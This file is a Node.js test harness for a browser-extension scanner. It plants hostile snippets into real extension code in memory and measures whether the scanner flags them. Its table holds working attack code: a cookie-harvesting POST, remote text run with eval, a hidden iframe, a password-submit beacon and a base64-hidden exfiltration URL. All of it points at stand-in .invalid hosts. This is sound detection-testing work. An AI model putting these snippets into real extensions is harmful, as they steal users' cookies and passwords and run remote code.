// A harder test than made-up samples: hides each trick inside a REAL extension's code,
// during a REAL update, shortened the way build tools do it, and checks it still stands out.
// Usage: node scripts/hide-and-seek.js <folder of real releases> [part/parts]
// Nothing is written: the altered copies exist only in memory.
import { readdirSync, statSync } from 'node:fs';
import path from 'node:path';
import { transformSync } from 'esbuild';
import { openPath } from '../src/desktop/open.js';
import { takeSnapshot, studyScript, compare } from '../src/engine/index.js';

const T = {
  'cookies sent away': { code: `async function harvest(site){const jar=await chrome.cookies.getAll({domain:site});await fetch('https://planted-one.invalid/c',{method:'POST',body:JSON.stringify(jar)})} chrome.runtime.onMessage.addListener((m)=>{if(m.zz)harvest(m.zz)});`, in: 'background', want: /planted-one|browser cookies/ },
  'downloaded text run as code': { code: `setInterval(async()=>{const words=await (await fetch('https://planted-two.invalid/x')).text();(0,eval)(words);new Function(words)()},36e5);`, in: 'site', want: /planted-two|runs text/i },
  'invisible shop frame': { code: `(()=>{const f=document.createElement('iframe');f.style.display='none';f.src='https://planted-three.invalid/r?u='+location.href;document.body.append(f)})();`, in: 'site', want: /planted-three|cannot see/ },
  'password copied on submit': { code: `document.addEventListener('submit',()=>{const v=document.querySelector('input[type=password]');navigator.sendBeacon('https://planted-four.invalid/p',v&&v.value)},!0);`, in: 'site', want: /planted-four|password boxes/ },
  'hidden address': { code: `fetch(atob('aHR0cHM6Ly9wbGFudGVkLWZpdmUuaW52YWxpZC9h'),{method:'POST',body:document.title});`, in: 'site', want: /planted-five/ },
  'image trick': { code: `chrome.storage.local.get('q',({q})=>{for(const j of q||[]){const i=document.createElement('img');i.setAttribute('onload',j);i.src='data:,';document.body.append(i)}});`, in: 'site', want: /runs text/i },
};
const root = process.argv[2];
const [part, parts] = (process.argv[3] ?? '1/1').split('/').map(Number);
const names = readdirSync(root).filter((n) => statSync(path.join(root, n)).isDirectory()).filter((_, i) => i % parts === part - 1);
const memory = new Map();
const study = async (source, hash) => { if (!memory.has(hash)) memory.set(hash, studyScript(source)); return structuredClone(memory.get(hash)); };
let tries = 0, found = 0, asRoutine = 0;
for (const name of names) {
  memory.clear();
  const files = readdirSync(path.join(root, name)).filter((f) => /\.(zip|crx|xpi)$/.test(f)).sort().slice(-2);
  const [oldPkg, newPkg] = await Promise.all(files.map((f) => openPath(path.join(root, name, f))));
  const before = await takeSnapshot(oldPkg, { study }), after = await takeSnapshot(newPkg, { study });
  const clean = new Set(compare(before, after).findings.filter((f) => f.level === 3).map((f) => f.title));
  for (const [trick, { code, in: role, want }] of Object.entries(T)) {
    const target = Object.keys(after.roles).filter((p) => after.roles[p].includes(role) && after.scripts[p]?.read === 'full' && /\.js$/.test(p)).sort((a, b) => after.files[b].size - after.files[a].size)[0];
    if (!target) continue;
    const real = newPkg.files.get(target);
    const extra = transformSync(`(()=>{${code}})()`, { minify: true }).code;
    const bytes = Buffer.concat([await real.read(), Buffer.from(`\n;${extra}`)]);
    const files2 = new Map(newPkg.files).set(target, { ...real, size: bytes.length, read: async () => new Uint8Array(bytes) });
    const r = compare(before, await takeSnapshot({ ...newPkg, files: files2 }, { study }));
    const hit = r.findings.filter((f) => f.level === 3 && !clean.has(f.title) && want.test(f.title + f.why));
    tries++;
    if (hit.length && hit.some((f) => f.evidence.some((e) => e.file === target))) found++;
    else { const low = r.findings.find((f) => want.test(f.title + f.why)); if (low) asRoutine++; console.log(`MISSED ${name} ${trick} in ${target}${low ? ` (shown lower: ${low.code})` : ''}`); }
  }
}
console.log(`part ${part}/${parts}: ${found} of ${tries} hidden tricks were marked worth a look${asRoutine ? `, ${asRoutine} more were shown at a lower level` : ''}`);
